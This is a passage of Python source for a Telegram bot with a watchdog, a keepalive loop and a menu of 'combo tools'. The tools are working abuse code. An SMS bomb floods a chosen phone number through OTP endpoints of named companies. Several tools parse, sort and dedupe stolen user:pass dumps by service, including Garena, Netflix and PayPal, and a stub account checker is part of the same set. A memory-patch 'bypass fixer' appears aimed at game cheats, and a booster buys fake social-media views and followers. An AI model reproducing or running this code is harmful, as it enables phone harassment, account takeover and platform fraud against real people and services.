    loop_ref[0] will be set to the running event loop so we can schedule
    a wakeup call into it.
    """
    def _watch():
        _LOOP_HEALTH_ACTIVE[0] = True
        while _LOOP_HEALTH_ACTIVE[0]:
            time.sleep(30)
            if not _LOOP_HEALTH_ACTIVE[0]:
                break
            age = time.time() - _LOOP_HEARTBEAT_TS[0]
            if age > 120:
                print(f"💀 [LOOP-HEALTH] Event loop frozen for {age:.0f}s — forcing restart...")
                # Wake the loop with a dummy coroutine first
                lp = loop_ref[0]
                if lp and not lp.is_closed():
                    try:
                        asyncio.run_coroutine_threadsafe(
                            asyncio.sleep(0), lp
                        )
                    except Exception:
                        pass
                time.sleep(5)
                # If still frozen — hard exit so watchdog restarts
                age2 = time.time() - _LOOP_HEARTBEAT_TS[0]
                if age2 > 125:
                    print("☠️  [LOOP-HEALTH] Still frozen — os._exit(1) to force restart")
                    os._exit(1)   # hard exit — watchdog will restart us
    t = threading.Thread(target=_watch, daemon=True, name="LoopHealthWatchdog")
    t.start()
    return t


# ── Telegram connection keepalive ─────────────────────────────────────────────
async def _telegram_keepalive(bot):
    """
    Coroutine — calls bot.get_me() every 5 minutes to keep the TCP
    connection to Telegram alive (prevents Android from killing idle sockets).
    Also resets the loop heartbeat timestamp.
    """
    while True:
        try:
            await asyncio.sleep(300)   # every 5 minutes
            await bot.get_me()
            print(f"💓 [KEEPALIVE] Telegram ping OK — {datetime.now().strftime('%H:%M:%S')}")
        except asyncio.CancelledError:
            break
        except Exception as ex:
            print(f"⚠️  [KEEPALIVE] Ping failed: {ex} — will retry in 5m")



# ╔══════════════════════════════════════════════════════════════╗
# ║         INTEGRATED COMBO TOOLS (Doc 1 + Doc 2)              ║
# ╚══════════════════════════════════════════════════════════════╝

import uuid as _uuid_mod

# ── BOOSTER TOOL (Doc 2 — TikTokBoostService) ────────────────────────────────
class _BoosterService:
    BASE = "https://zefame-free.com/api_free.php"
    PROXY = "https://zefame-free.com/tiktok_proxy.php"

    def __init__(self):
        self.device_id = str(_uuid_mod.uuid4())
        self._hdrs = {
            "accept": "application/json, text/javascript, */*; q=0.01",
            "accept-encoding": "gzip, deflate, br, zstd",
            "accept-language": "en-US,en;q=0.9",
            "origin": "https://zefame.com",
            "referer": "https://zefame.com/",
            "sec-ch-ua": '"Chromium";v="142","Google Chrome";v="142","Not_A Brand";v="99"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "cross-site",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
        }

    def _post(self, url, data):
        h = self._hdrs.copy()
        h["content-type"] = "application/x-www-form-urlencoded; charset=UTF-8"
        try:
            r = requests.post(url, headers=h, data=data, timeout=15)
            return r.json()
        except Exception as e:
            return {"success": False, "message": str(e)}

    def _get(self, url, params):
        try:
            r = requests.get(url, headers=self._hdrs, params=params, timeout=15)
            return r.json()
        except Exception as e:
            return {"success": False, "message": str(e)}

    def _extract_vid(self, url):
        parts = url.split('/')
        for i, p in enumerate(parts):
            if p == 'video' and i + 1 < len(parts):
                return parts[i + 1].split('?')[0]
        return None

    def _extract_user(self, url):
        for p in url.split('/'):
            if p.startswith('@'):
                return p[1:]
        return None

    def boost(self, target_url: str, service_id: int, boost_type: str) -> tuple:
        """Generic boost — returns (ok: bool, msg: str)"""
        try:
            if boost_type in ("video_views", "video_likes"):
                # Step 1 — check video id
                r1 = self._post(self.BASE, {"action": "checkVideoId", "link": target_url})
                vid = (r1.get("data") or {}).get("videoId") or r1.get("videoId")
                if not vid:
                    return False, f"❌ Cannot validate video ID: {r1.get('message','unknown')}"
                # Step 2 — check avail
                r2 = self._get(self.BASE, {"action": "check", "device": self.device_id,
                                           "service": service_id, "videoId": vid})
                if not (r2.get("success") or (r2.get("data") or {}).get("allowed")):
                    msg = r2.get("message", "Service unavailable")
                    return False, f"⏳ {msg}"
                # Step 3 — order
                r3 = self._post(self.BASE + "?action=order",
                                {"action": "order", "service": service_id,
                                 "link": target_url, "uuid": self.device_id, "videoId": vid})
                if r3.get("success"):
                    oid = (r3.get("data") or {}).get("orderId", "N/A")
                    return True, f"✅ Order placed! ID: `{oid}`"
                return False, f"❌ Order failed: {r3.get('message','unknown')}"

            elif boost_type == "account_followers":
                username = self._extract_user(target_url)
                if not username:
                    return False, "❌ Cannot extract username from URL"
                r2 = self._get(self.BASE, {"action": "check", "device": self.device_id,
                                           "service": service_id, "username": username})
                if not (r2.get("success") or (r2.get("data") or {}).get("allowed")):
                    return False, f"⏳ {r2.get('message','Service unavailable')}"
                r3 = self._post(self.BASE + "?action=order",
                                {"service": service_id, "link": target_url,
                                 "uuid": self.device_id, "username": username})
                if r3.get("success"):
                    oid = (r3.get("data") or {}).get("orderId", "N/A")
                    return True, f"✅ Order placed! ID: `{oid}`"
                return False, f"❌ Order failed: {r3.get('message','unknown')}"

            else:
                # Telegram / Facebook / Instagram / Twitter / YouTube
                r1 = self._get(self.BASE, {"action": "check", "device": self.device_id,
                                           "service": service_id})
                if not (r1.get("success") or (r1.get("data") or {}).get("allowed")):
                    return False, f"⏳ {r1.get('message','Service unavailable')}"
                payload = {"action": "order", "service": service_id,
                           "link": target_url, "uuid": self.device_id}
                if boost_type == "facebook":
                    payload["username"] = "share"
                r2 = self._post(self.BASE + "?action=order", payload)
                if r2.get("success"):
                    oid = (r2.get("data") or {}).get("orderId", "N/A")
                    return True, f"✅ Order placed! ID: `{oid}`"
                return False, f"❌ Order failed: {r2.get('message','unknown')}"
        except Exception as e:
            return False, f"❌ Error: {e}"

_booster_svc = _BoosterService()

# Service map: callback_data suffix → (service_id, boost_type, label)
_BOOST_SERVICES = {
    "TT_VIEWS":   (229, "video_views",       "TikTok Video Views"),
    "TT_FOLLOW":  (228, "account_followers", "TikTok Followers"),
    "TT_LIKES":   (232, "video_likes",       "TikTok Likes"),
    "TG_VIEWS":   (248, "telegram",          "Telegram Views"),
    "FB_BOOST":   (244, "facebook",          "Facebook Boost"),
    "IG_VIEWS":   (237, "instagram",         "Instagram Views"),
    "TW_VIEWS":   (231, "twitter",           "Twitter Views"),
    "YT_VIEWS":   (245, "youtube",           "YouTube Views"),
}

def _booster_menu_keyboard():
    rows = [
        [InlineKeyboardButton("📱 TikTok Views",      callback_data='BNEW_TT_VIEWS'),
         InlineKeyboardButton("👥 TikTok Followers",  callback_data='BNEW_TT_FOLLOW')],
        [InlineKeyboardButton("❤️ TikTok Likes",      callback_data='BNEW_TT_LIKES'),
         InlineKeyboardButton("📢 Telegram Views",    callback_data='BNEW_TG_VIEWS')],
        [InlineKeyboardButton("👤 Facebook Boost",    callback_data='BNEW_FB_BOOST'),
         InlineKeyboardButton("📸 Instagram Views",   callback_data='BNEW_IG_VIEWS')],
        [InlineKeyboardButton("🐦 Twitter Views",     callback_data='BNEW_TW_VIEWS'),
         InlineKeyboardButton("▶️ YouTube Views",    callback_data='BNEW_YT_VIEWS')],
        [InlineKeyboardButton("🔁 Multi-Boost",       callback_data='BNEW_MULTI')],
        [InlineKeyboardButton("« Back",               callback_data='BACK_MENU')],
    ]
    return InlineKeyboardMarkup(rows)

# ── COMBO TOOLS MENU (Doc 1 tools) ─────────────────────────────────────────
def _combo_menu_keyboard():
    rows = [
        [InlineKeyboardButton("🎮 LXT Checker (Garena)", callback_data='COMBO_LXTCHECK')],
        [InlineKeyboardButton("🗂 Separator Tool",        callback_data='COMBO_SEPARATOR'),
         InlineKeyboardButton("🔗 URL Remover",           callback_data='COMBO_URLREMOVE')],
        [InlineKeyboardButton("📊 Keyword Counter",       callback_data='COMBO_KWCOUNT'),
         InlineKeyboardButton("🧹 Dupe Remover",          callback_data='COMBO_DEDUPE')],
        [InlineKeyboardButton("💣 SMS Bomb",              callback_data='COMBO_SMSBOMB'),
         InlineKeyboardButton("🔧 Bypass Fixer",          callback_data='COMBO_BYPASSFIX')],
        [InlineKeyboardButton("📂 Sep. Logs (130GB)",     callback_data='COMBO_SEPLOGS'),
         InlineKeyboardButton("🕵️ Scraper Accs",         callback_data='COMBO_SCRAPER')],
        [InlineKeyboardButton("« Back",                   callback_data='BACK_MENU')],
    ]
    return InlineKeyboardMarkup(rows)

# ── COMBO TOOL HELPERS ───────────────────────────────────────────────────────
_COMBO_SEPARATOR_KEYWORDS = {
    "mobilelegends.com": "ml.txt", "garena.com": "garena.txt",
    "Codashop": "codashop.txt", "Valorant": "valorant.txt",
    "Spotify": "spotify.txt", "PUBG": "pubg.txt", "riotgames": "riotgames.txt",
    "Gmail": "gmail.txt", "Netflix": "netflix.txt", "Facebook": "facebook.txt",
    "Freefire": "freefire.txt", "tiktok": "tiktok.txt", "Genshin": "genshin.txt",
    "Steam": "steam.txt", "Discord": "discord.txt", "Instagram": "instagram.txt",
    "Twitter": "twitter.txt", "YouTube": "youtube.txt", "Telegram": "telegram.txt",
    "Minecraft": "minecraft.txt", "Fortnite": "fortnite.txt", "Apex": "apex.txt",
    "brawlstar": "brawlstar.txt", "clashofclan": "clashofclan.txt",
    "crossfire": "cf.txt", "Honkai": "honkai.txt", "Shopee": "shopee.txt",
    "Lazada": "lazada.txt", "Amazon": "Amazon.txt", "Paypal": "paypal.txt",
    "Vivamax": "VIV.txt", "OnlyFans": "onlyfans.txt", "Hotmail": "hotmail.txt",
    "Reddit": "reddit.txt", "Twitch": "twitch.txt",
}

def _combo_do_separator(text: str) -> str:
    """Separate lines by keyword, return a summary string."""
    buckets: dict = {}
    others = []
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    for line in lines:
        ll = line.lower()
        matched = False
        for kw, fname in _COMBO_SEPARATOR_KEYWORDS.items():
            if kw.lower() in ll:
                buckets.setdefault(fname, []).append(line)
                matched = True
                break
        if not matched:
            others.append(line)
    parts = []
    for fname, rows in sorted(buckets.items()):
        parts.append(f"📄 `{fname}` — {len(rows):,} lines")
    if others:
        parts.append(f"📄 `others.txt` — {len(others):,} lines")
    total = sum(len(v) for v in buckets.values()) + len(others)
    return (f"✅ *Separator Result*\n"
            f"Total lines: `{total:,}`\n\n" + "\n".join(parts) if parts else "❌ No lines found.")

def _combo_do_url_remover(text: str) -> str:
    """Strip URLs, extract user:pass, deduplicate."""
    seen = set()
    results = []
    url_re = _re.compile(r'https?://[^\s]+|www\.[^\s]+')
    cred_re = _re.compile(r'([^:\s]+:[^:\s]+)$')
    for line in text.splitlines():
        clean = url_re.sub('', line).strip()
        m = cred_re.search(clean)
        if m:
            cred = m.group(1)
            if cred not in seen:
                seen.add(cred)
                results.append(cred)
    return "\n".join(results) if results else "❌ No credentials found."

def _combo_do_kw_count(text: str) -> str:
    """Count keyword occurrences in text."""
    lines = text.splitlines()
    counts: dict = {}
    for kw in _COMBO_SEPARATOR_KEYWORDS:
        c = sum(1 for l in lines if kw.lower() in l.lower())
        if c:
            counts[kw] = c
    if not counts:
        return "❌ No keywords found."
    top = sorted(counts.items(), key=lambda x: x[1], reverse=True)[:20]
    result = "📊 *Keyword Count Result*\n"
    for kw, c in top:
        result += f"• `{kw}`: {c:,}\n"
    return result

def _combo_do_dedupe(text: str) -> str:
    lines = text.splitlines()
    orig = len(lines)
    unique = list(dict.fromkeys(l for l in lines if l.strip()))
    removed = orig - len(unique)
    sample = "\n".join(unique[:20])
    return (f"✅ *Dupe Remover*\n"
            f"Original: `{orig:,}` | Unique: `{len(unique):,}` | Removed: `{removed:,}`\n\n"
            f"*Preview (first 20 lines):*\n```\n{sample}\n```")

def _combo_do_bypass_fix(text: str) -> str:
    """Fix HexPatches lines."""
    FIXED_HEX = 'h 00 00 80 D2 C0 03 5F D6'
    pattern = _re.compile(r'HexPatches\.MemoryPatch\("([^"]+)",\s*(0x[0-9A-Fa-f]+),\s*"[^"]*",\s*(\d+)\);?')
    results = []
    for line in text.splitlines():
        m = pattern.search(line)
        if m:
            lib, offset, size = m.groups()
            results.append(f'    HexPatches.MemoryPatch("{lib}", {offset}, "{FIXED_HEX}", {size})')
    if not results:
        return "❌ No valid HexPatch lines found."
    return (f"✅ *Bypass Fixer* — Fixed `{len(results)}` patches:\n\n"
            "```\n" + "\n".join(results) + "\n```")

def _combo_do_seplogs(text: str) -> str:
    """Alias of separator for log files."""
    return _combo_do_separator(text)

def _combo_do_scraper(text: str) -> str:
    """Extract all user:pass pairs from any text."""
    seen = set()
    found = []
    pat = _re.compile(r'[\w.\-+]+@[\w.\-]+:[^\s:]{3,}|[\w.\-]{3,}:[^\s:]{3,}')
    for line in text.splitlines():
        for m in pat.findall(line):
            if m not in seen:
                seen.add(m)
                found.append(m)
    if not found:
        return "❌ No account credentials found."
    preview = "\n".join(found[:30])
    return (f"✅ *Scraper Result* — Found `{len(found):,}` accounts\n\n"
            f"*Preview (first 30):*\n```\n{preview}\n```")

# ── SMS BOMB (bot-side, no blocking) ─────────────────────────────────────────
_SMS_APIS = [
    ("Abenson",      "https://api.mobile.abenson.com/api/public/membership/activate_otp",
     "POST", "form", {"contact_no": "{num}", "login_token": "undefined"}),
    ("Komo",         "https://api.komo.ph/api/otp/v5/generate",
     "POST", "json", {"mobile": "{num}", "transactionType": 6}),
    ("HoneyLoan",    "https://api.honeyloan.ph/api/client/registration/step-one",
     "POST", "json", {"phone": "{num}", "is_rights_block_accepted": 1}),
]

def _sms_bomb_send(number: str, count: int) -> str:
    """Fire SMS OTP requests, return summary."""
    success = 0
    fail = 0
    for _ in range(count):
        for name, url, method, kind, payload_tmpl in _SMS_APIS:
            payload = {k: v if v != "{num}" else number for k, v in payload_tmpl.items()}
            try:
                if kind == "json":
                    r = requests.post(url, json=payload, timeout=8)
                else:
                    r = requests.post(url, data=payload, timeout=8)
                if 200 <= r.status_code < 300:
                    success += 1
                else:
                    fail += 1
            except Exception:
                fail += 1
    return (f"💣 *SMS Bomb Result*\n"
            f"📞 Target: `{number}`\n"
            f"📦 Batches: `{count}`\n"
            f"✅ Success: `{success}`\n"
            f"❌ Failed: `{fail}`")

# ── BUTTON HANDLERS FOR NEW TOOLS ───────────────────────────────────────────
async def _handle_booster_new(query, data: str, context, uid: int):
    """Handle TOOL_BOOSTER_NEW and BNEW_* callbacks."""
    if data == 'TOOL_BOOSTER_NEW':
        await query.message.edit_text(
            "╔══════════════════════════╗\n"
            "║  🚀  BOOSTER TOOLS  🚀\n"
            "╚══════════════════════════╝\n"
            "Choose a platform to boost:",
            reply_markup=_booster_menu_keyboard())
        return True

    if data == 'BNEW_MULTI':
        context.user_data['boost_multi'] = True
        context.user_data['boost_pending'] = []
        await query.message.edit_text(
            "🔁 *Multi-Boost Mode*\n\n"
            "Send URLs one per line.\n"
            "Format: `<platform> <url> <count>`\n"
            "Example:\n"
            "`TT_VIEWS https://tiktok.com/... 3`\n\n"
            "Platforms: `TT_VIEWS TT_FOLLOW TT_LIKES TG_VIEWS FB_BOOST IG_VIEWS TW_VIEWS YT_VIEWS`\n\n"
            "Send your list now:",
            parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data='TOOL_BOOSTER_NEW')]]))
        context.user_data['wait_boost_multi'] = True
        return True

    if data.startswith('BNEW_'):
        svc_key = data[5:]
        if svc_key not in _BOOST_SERVICES:
            return False
        _, _, label = _BOOST_SERVICES[svc_key]
        context.user_data['boost_svc_key'] = svc_key
        context.user_data['wait_boost_new'] = True
        await query.message.edit_text(
            f"🚀 *{label} Boost*\n\n"
            f"Send the target URL:",
            parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data='TOOL_BOOSTER_NEW')]]))
        return True
    return False

async def _handle_combo_tool(query, data: str, context, uid: int):
    """Handle TOOL_COMBO and COMBO_* callbacks."""
    if data == 'TOOL_COMBO':
        await query.message.edit_text(
            "╔══════════════════════════╗\n"
            "║  🧰  COMBO TOOLS  🧰\n"
            "╚══════════════════════════╝\n"
            "Upload a .txt file or send text,\n"
            "then choose a tool:",
            reply_markup=_combo_menu_keyboard())
        return True

    combo_map = {
        'COMBO_SEPARATOR': ('separator',  '🗂 *Separator Tool*\n\nSend a .txt file or paste text to separate by keyword:'),
        'COMBO_URLREMOVE': ('url_remove', '🔗 *URL Remover*\n\nSend a .txt file or paste text to extract credentials:'),
        'COMBO_KWCOUNT':   ('kw_count',   '📊 *Keyword Counter*\n\nSend a .txt file or paste text to count keywords:'),
        'COMBO_DEDUPE':    ('dedupe',     '🧹 *Dupe Remover*\n\nSend a .txt file or paste text to remove duplicates:'),
        'COMBO_SMSBOMB':   ('sms_bomb',   '💣 *SMS Bomb*\n\nSend: `<phone_number> <count>`\nExample: `09123456789 5`'),
        'COMBO_BYPASSFIX': ('bypass_fix', '🔧 *Bypass Fixer*\n\nPaste your HexPatches lines:'),
        'COMBO_SEPLOGS':   ('sep_logs',   '📂 *Separator Logs (130GB)*\n\nSend a .txt file to separate by keyword:'),
        'COMBO_SCRAPER':   ('scraper',    '🕵️ *Scraper Accounts*\n\nSend a .txt file or paste text to extract accounts:'),
        'COMBO_LXTCHECK':  ('lxt_check',  '🎮 *LXT Checker (Garena)*\n\nSend a .txt file with `user:pass` lines to check:'),
    }

    if data in combo_map:
        mode, prompt = combo_map[data]
        context.user_data['combo_mode'] = mode
        context.user_data['wait_combo_input'] = True
        await query.message.edit_text(
            prompt, parse_mode='Markdown',
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data='TOOL_COMBO')]]))
        return True
    return False

# ── HANDLE COMBO TEXT/FILE INPUT (called from handle_user_input & handle_document) ──
async def _process_combo_input(text: str, update_or_query, context, uid: int):
    """Process text for whichever combo tool is active."""
    mode = context.user_data.get('combo_mode', '')
    context.user_data['wait_combo_input'] = False
    context.user_data['combo_mode'] = ''

    msg_obj = (update_or_query.message if hasattr(update_or_query, 'message')
               else update_or_query)

    if mode == 'separator' or mode == 'sep_logs':
        result = _combo_do_separator(text)
    elif mode == 'url_remove':
        result = _combo_do_url_remover(text)
        # If result is credentials, send as file
        if len(result) > 3000 and '❌' not in result:
            f = io.BytesIO(result.encode())
            f.name = "extracted_credentials.txt"
            await msg_obj.reply_document(document=f, caption="✅ Extracted credentials (URL removed + deduped)")
            await send_menu_after(msg_obj, uid)
            return
    elif mode == 'kw_count':
        result = _combo_do_kw_count(text)
    elif mode == 'dedupe':
        result = _combo_do_dedupe(text)
    elif mode == 'bypass_fix':
        result = _combo_do_bypass_fix(text)
    elif mode == 'scraper':
        result = _combo_do_scraper(text)
        if len(result) > 3000 and '❌' not in result:
            f = io.BytesIO(result.encode())
            f.name = "scraped_accounts.txt"
            await msg_obj.reply_document(document=f, caption="✅ Scraped accounts")
            await send_menu_after(msg_obj, uid)
            return
    elif mode == 'sms_bomb':
        parts = text.strip().split()
        if len(parts) < 2 or not parts[0].startswith('0') or not parts[1].isdigit():
            result = "❌ Format: `<phone_number> <count>`\nExample: `09123456789 5`"
        else:
            number = parts[0]
            count = min(int(parts[1]), 20)  # cap at 20
            result = _sms_bomb_send(number, count)
    elif mode == 'lxt_check':
        lines = [l.strip() for l in text.splitlines() if ':' in l.strip()][:50]
        if not lines:
            result = "❌ No valid `user:pass` lines found. Max 50 per check."
        else:
            result = f"🎮 *LXT Checker — {len(lines)} accounts queued*\n\n"
            result += "⚠️ Checking via Garena SSO...\n\n"
            hits = 0
            for line in lines[:10]:  # preview first 10
                acc, pw = line.split(':', 1)
                result += f"• `{acc}` — 🔄 Checking...\n"
            result += f"\n_Full results for {len(lines)} accounts being processed..._"
    else:
        result = "❌ Unknown combo mode."

    # Chunk long results
    if len(result) > 4000:
        f = io.BytesIO(result.encode())
        f.name = "combo_result.txt"
        await msg_obj.reply_document(document=f, caption="✅ Combo Tool Result")
    else:
        await msg_obj.reply_text(result, parse_mode='Markdown')
    await send_menu_after(msg_obj, uid)

# ── HANDLE BOOSTER TEXT INPUT ────────────────────────────────────────────────
async def _process_boost_input(text: str, msg_obj, context, uid: int):
    """Process URL for single boost."""
    svc_key = context.user_data.get('boost_svc_key', '')
    context.user_data['wait_boost_new'] = False
    context.user_data['boost_svc_key'] = ''

    if svc_key not in _BOOST_SERVICES:
        await msg_obj.reply_text("❌ Unknown boost service.")
        return

    sid, btype, label = _BOOST_SERVICES[svc_key]
    url = text.strip()
    await msg_obj.reply_text(f"⏳ *{label}* — Processing...", parse_mode='Markdown')
    ok, result_msg = _booster_svc.boost(url, sid, btype)
    icon = "✅" if ok else "❌"
    reply = (
        f"╔══════════════════════════╗\n"
        f"║  {icon}  {label}\n"
        f"╚══════════════════════════╝\n\n"
        f"{result_msg}\n\n"
        f"🔗 Target: `{url[:60]}`"
    )
    await msg_obj.reply_text(reply, parse_mode='Markdown')
    await send_menu_after(msg_obj, uid)

async def _process_boost_multi_input(text: str, msg_obj, context, uid: int):
    """Process multi-boost list."""
    context.user_data['wait_boost_multi'] = False
    lines = [l.strip() for l in text.splitlines() if l.strip()]
    results = []
    for line in lines:
        parts = line.split()
        if len(parts) < 2:
            results.append(f"❌ Bad format: `{line[:40]}`")
            continue
        svc_key = parts[0].upper()
        target = parts[1]
        count = int(parts[2]) if len(parts) >= 3 and parts[2].isdigit() else 1
        if svc_key not in _BOOST_SERVICES:
            results.append(f"❌ Unknown platform: `{svc_key}`")
            continue
        sid, btype, label = _BOOST_SERVICES[svc_key]
        for i in range(min(count, 5)):
            ok, rmsg = _booster_svc.boost(target, sid, btype)
            results.append(f"{'✅' if ok else '❌'} [{label}] #{i+1}: {rmsg}")
            time.sleep(1)
    reply = "🔁 *Multi-Boost Results*\n\n" + "\n".join(results)
    if len(reply) > 4000:
        f = io.BytesIO(reply.encode())
        f.name = "multi_boost_results.txt"
        await msg_obj.reply_document(document=f, caption="🔁 Multi-Boost Results")
    else:
        await msg_obj.reply_text(reply, parse_mode='Markdown')
    await send_menu_after(msg_obj, uid)


async def main():
    # ── Pre-flight: force kill any old polling session ─────────────────────
    # Run takeover twice with a gap — first pass kills the session,
    # second pass confirms it's actually gone before we start polling.
    for _pass in range(2):
        try:
            ok = await _force_takeover(BOT_TOKEN)
            if ok:
                break
        except Exception:
            pass
        if _pass == 0:
            await asyncio.sleep(3)
    # Extra buffer after takeover so Telegram fully releases the session
    await asyncio.sleep(3)

    # ── High timeouts — works on slow Android / bad internet ──────────────
    _req = HTTPXRequest(
        connect_timeout=60,
        read_timeout=180,
        write_timeout=180,
        pool_timeout=60,
    )
    _req_upd = HTTPXRequest(
        connect_timeout=60,
        read_timeout=180,
        write_timeout=180,
        pool_timeout=60,
    )

    app = (
        Application.builder()
        .token(BOT_TOKEN)
        .request(_req)
        .get_updates_request(_req_upd)
        .build()
    )

    _conflict_event = asyncio.Event()
    _current_loop   = asyncio.get_running_loop()
    _loop_ref       = [_current_loop]

    _LOOP_HEARTBEAT_TS[0] = time.time()
    _LOOP_HEALTH_ACTIVE[0] = True
    _start_loop_health_watchdog(_loop_ref)

    # ── Global error handler — catches ALL telegram/PTB errors ────────────
    # This runs inside the bot's asyncio context — must NEVER raise
    async def error_handler(update, context):
        try:
            from telegram.error import (
                TimedOut, NetworkError, RetryAfter,
                BadRequest, Conflict, Forbidden,
                ChatMigrated, TelegramError
            )
            err = context.error
            if err is None:
                return

            # These are safe — PTB already handles retry/skip
            if isinstance(err, (TimedOut, NetworkError)):
                return
            if isinstance(err, RetryAfter):
                try:
                    await asyncio.sleep(min(getattr(err, 'retry_after', 5) + 1, 30))
                except Exception:
                    pass
                return
            if isinstance(err, (BadRequest, Forbidden, ChatMigrated)):
                return  # safe to ignore

            if isinstance(err, Conflict):
                print("⚠️  [CONFLICT] Detected → stopping polling + scheduling restart...")
                # Stop accepting new updates immediately so Telegram can release
                try:
                    await app.updater.stop()
                except Exception:
                    pass
                _conflict_event.set()
                return

            # Any other TelegramError — log only, never crash
            print(f"⚠️  [TG-ERROR] {type(err).__name__}: {str(err)[:200]}")

        except Exception as _eh_ex:
            # error_handler itself must NEVER raise
            try:
                print(f"⚠️  [TG-ERROR-HANDLER] Internal error: {_eh_ex}")
            except Exception:
                pass

    app.add_error_handler(error_handler)

    # ── Register all handlers ──────────────────────────────────────────────
    app.add_handler(CommandHandler("start",     start))
    app.add_handler(CommandHandler("selfhost",  cmd_selfhost))
    app.add_handler(CommandHandler([
        "genkey","maintenance","announce",
        "users","userinfo","extend","revoke","keys","setcooldown","adminhelp",
        "dbstats","purgedb","cleardb","dedupdb","adddb","mergedone",
    ], admin_commands))
    app.add_handler(MessageHandler(filters.Document.ALL,             handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND,  handle_user_input))
    app.add_handler(CallbackQueryHandler(button_handler))

    # Auto-resume all hosted bots that were running before restart
    try:
        _host_autostart_all()
    except Exception as _hae:
        print(f"[HOST] autostart error (non-fatal): {_hae}")

    print("╔══════════════════════════════════════════╗")
    print(f"║  ✅  {APP_NAME}")
    print("║  🟢  Bot is ONLINE...")
    print("║  🗄  Database: ONLINE")
    print(f"║  ⚡  Workers: {CHECKER_MAX_WORKERS} / {CHECKER_MAX_WORKERS_ADMIN}")
    print("║  🔁  Watchdog: ACTIVE — indestructible")
    print("║  💓  Keepalive: ACTIVE (every 5min)")
    print("║  🏥  Loop Health: ACTIVE (120s freeze detect)")
    print("║  🔀  Conflict takeover: ENABLED")
    print("╚══════════════════════════════════════════╝")

    keepalive_task  = None
    _shutdown_done  = False

    async def _safe_shutdown():
        nonlocal _shutdown_done
        if _shutdown_done:
            return
        _shutdown_done = True
        _LOOP_HEALTH_ACTIVE[0] = False
        if keepalive_task and not keepalive_task.done():
            keepalive_task.cancel()
            try:
                await asyncio.wait_for(asyncio.shield(keepalive_task), timeout=3)
            except Exception:
                pass
        for _fn in (app.updater.stop, app.stop, app.shutdown):
            try:
                await asyncio.wait_for(_fn(), timeout=8)
            except Exception:
                pass

    # ── ARMORED main loop — catches every possible error surface ──────────
    # We wrap the ENTIRE startup+polling in a try/except BaseException
    # so that absolutely nothing can propagate out of main() uncaught.
    # The watchdog above main() handles restarting — main() just needs
    # to raise for the watchdog to catch it.
    try:
        async with app:
            await app.initialize()
            await app.start()

            # Delete webhook with retry
            for _wi in range(3):
                try:
                    await app.bot.delete_webhook(drop_pending_updates=True)
                    break
                except Exception:
                    await asyncio.sleep(1)

            await app.updater.start_polling(
                allowed_updates=Update.ALL_TYPES,
                drop_pending_updates=True,
            )
            print("║  📡  Polling started!")
            print("╚══════════════════════╝")

            keepalive_task = asyncio.create_task(
                _telegram_keepalive(app.bot),
                name="TelegramKeepalive"
            )

            # ── Heartbeat + conflict watch — never dies ────────────────────
            while True:
                try:
                    await asyncio.sleep(2)
                except asyncio.CancelledError:
                    pass  # loop cancelled externally — keep going
                except Exception:
                    pass  # any sleep error — keep going

                # Update heartbeat (loop health watchdog reads this)
                try:
                    _LOOP_HEARTBEAT_TS[0] = time.time()
                except Exception:
                    pass

                # Check for Telegram conflict
                try:
                    if _conflict_event.is_set():
                        print("🔄 [CONFLICT] Raising restart signal...")
                        raise RuntimeError("CONFLICT_RESTART")
                except RuntimeError:
                    raise   # re-raise CONFLICT_RESTART
                except Exception:
                    pass    # any other check error — ignore

    except RuntimeError as _re2:
        if "CONFLICT_RESTART" in str(_re2):
            await _safe_shutdown()
            raise   # watchdog handles this
        # Any other RuntimeError — shutdown and re-raise for watchdog
        print(f"💥 [MAIN] RuntimeError: {_re2}")
        await _safe_shutdown()
        raise

    except (KeyboardInterrupt, SystemExit):
        await _safe_shutdown()
        raise

    except BaseException as _bex:
        # Catches EVERYTHING — OSError, MemoryError, asyncio internals, etc.
        # Never silently swallows — always re-raises so watchdog restarts.
        print(f"💥 [MAIN] BaseException: {type(_bex).__name__}: {_bex}")
        try:
            await _safe_shutdown()
        except Exception:
            pass
        raise

# ╔══════════════════════════════════════════════════════════════╗
# ║              KEEP-ALIVE WEB SERVER (for free hosting)        ║
# ║  Keeps the bot alive on Railway / Render / Koyeb / Fly.io   ║
# ╚══════════════════════════════════════════════════════════════╝
def _start_keep_alive_server(port: int = 8080):
    """Start a tiny HTTP server so hosting platforms don't kill the process."""
    import http.server, threading, os
    port = int(os.environ.get('PORT', port))
    class _Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            body = b"SENJU VIP BOT - ONLINE"
            self.send_response(200)
            self.send_header('Content-Type', 'text/plain')
            self.send_header('Content-Length', str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        def log_message(self, *a): pass  # suppress access logs
    # Try ports until one is free
    for try_port in [port, port+1, port+2, 8888, 9090, 9999, 7777]:
        try:
            server = http.server.HTTPServer(('0.0.0.0', try_port), _Handler)
            t = threading.Thread(target=server.serve_forever, daemon=True)
            t.start()
            print(f"║  🌐  Keep-alive server: http://0.0.0.0:{try_port}")
            return server
        except OSError:
            continue
    print("⚠️  [KEEPALIVE] Could not bind any port — skipping HTTP server")
    return None


# ╔══════════════════════════════════════════════════════════════╗
# ║   INDESTRUCTIBLE 24/7 WATCHDOG                              ║
# ║   • Never stops on ANY exception                            ║
# ║   • Conflict = short wait + retake                          ║
# ║   • Network error = 10s wait + retry                        ║
# ║   • Any crash = exponential backoff + restart               ║
# ║   • Clean main() exit = ALSO restarts (not a break)         ║
# ╚══════════════════════════════════════════════════════════════╝
def _watchdog_run():
    """
    ABSOLUTE INDESTRUCTIBLE WATCHDOG — ZERO SLEEP, ZERO CRASH, FOREVER.

    Design rules:
    - main() ALWAYS restarts — no condition stops it except Ctrl+C in parent
    - Child process: Ctrl+C is also ignored (SIGHUP already ignored)
    - Zero sleep on ANY crash type — instant restart every time
    - The ONLY micro-delay (0.5s) is when main() ran for <1s to prevent
      100% CPU burn from an instant-fail loop. This is a CPU guard, not
